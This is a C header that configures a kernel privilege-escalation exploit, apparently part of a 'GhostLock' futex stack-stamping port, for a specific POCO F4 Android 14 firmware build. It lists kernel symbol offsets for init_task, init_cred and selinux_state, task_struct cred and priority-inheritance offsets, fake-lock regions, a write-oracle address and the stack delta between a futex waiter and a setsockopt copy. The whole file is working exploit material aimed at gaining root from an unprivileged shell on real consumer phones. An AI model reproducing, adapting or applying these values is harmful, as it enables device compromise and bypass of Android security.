/*
 * Target profile for the munch stack-stamping GhostLock port.
 *
 * Device: POCO F4 Global (munch_global / 22021211RG), SM8250, Android 14,
 * HyperOS V816.0.12.0.ULMMIXM, kernel 4.19.157-perf-g1f9b135a6fcc,
 * built Fri Apr 17 04:51:17 UTC 2026. Shell uid 2000, locked bootloader.
 *
 * Provenance: symbolized ELF recovered from the exact shipped
 * firmware/kernel.Image with vmlinux-to-elf (135,665 symbols), then verified
 * against munch's own vmlinux-to-elf nm output. Do not reuse these values on
 * any other kernel build or firmware.
 */
#ifndef TARGET_MUNCH_STAMP_H
#define TARGET_MUNCH_STAMP_H

/* Symbol VAs minus _text = 0xffffff8008080000. */
#define OFF_INIT_TASK              0x2d9c1c0ULL
#define OFF_INIT_CRED              0x2dabe18ULL
#define OFF_INIT_STACK             0x2d80000ULL
#define OFF_SELINUX_STATE          0x3b12000ULL
#define OFF_PERF_PARANOID          0x2d8e234ULL
#define OFF_RND_VA_SPACE           0x2d8e348ULL
#define OFF_SCHED_SETSCHED         0x827a0ULL
#define OFF_SCHEDULE               0x148e930ULL
#define OFF_KALLSYMS_LOOKUP_NAME   0x1263a0ULL

/* Direct-map alias of the random.boot_id data buffer (KASLR-independent P0
 * alias), used only as a harmless readable 8-byte write oracle. */
#define MUNCH_BOOTID_ALIAS         0xffffff8002eb5848ULL

/* Disjoint zero 32-byte regions inside init_task for successive same-boot
 * stages. The first stage's fake lock is dirtied by the chainwalk, so later
 * stages must not reuse it. */
#define MUNCH_FAKE_LOCK1_OFF       0x900
#define MUNCH_FAKE_LOCK2_OFF       0x940

/* Lengths from adjacent symbols in the recovered munch symbol table. */
#define LEN_SCHEDULE               0xdf8ULL
#define LEN_SCHED_SETSCHED         0x38ULL

/* task_struct offsets already used by the munch target header and cross-checked
 * against the sibling 4.19 layouts; recheck against munch disassembly before
 * treating any new field as proven. */
#define TASK_PRIO                  0xac
#define TASK_CRED                  0x7e8
#define TASK_PI_WAITERS            0x8c0
#define TASK_PI_LOCK               0x8b4
#define TASK_PI_BLOCKED            0x8d8

/*
 * Stack geometry:
 *   futex rt_mutex_waiter = SP0 - 0x198
 *   do_ip_setsockopt MCAST 0x108-byte copy destination = SP0 - 0x210
 *   => STAMP_DEPTH - WAITER_DEPTH = 0x210 - 0x198 = 0x78.
 * The relative delta is verified from the reconstructed munch ELF's frame
 * arithmetic. Absolute top-relative depths remain to be measured by the
 * read-only perf depth probe on the device; the code only needs the relative
 * delta for STAMP_OFF(f).
 */
#define MUNCH_STAMP_DELTA          0x78
#define STAMP_OFF(f)               (MUNCH_STAMP_DELTA + (f))

_Static_assert(STAMP_OFF(0x48) + 8 <= 0x108,
               "waiter fields must fit inside the 264-byte MCAST copy");

#endif
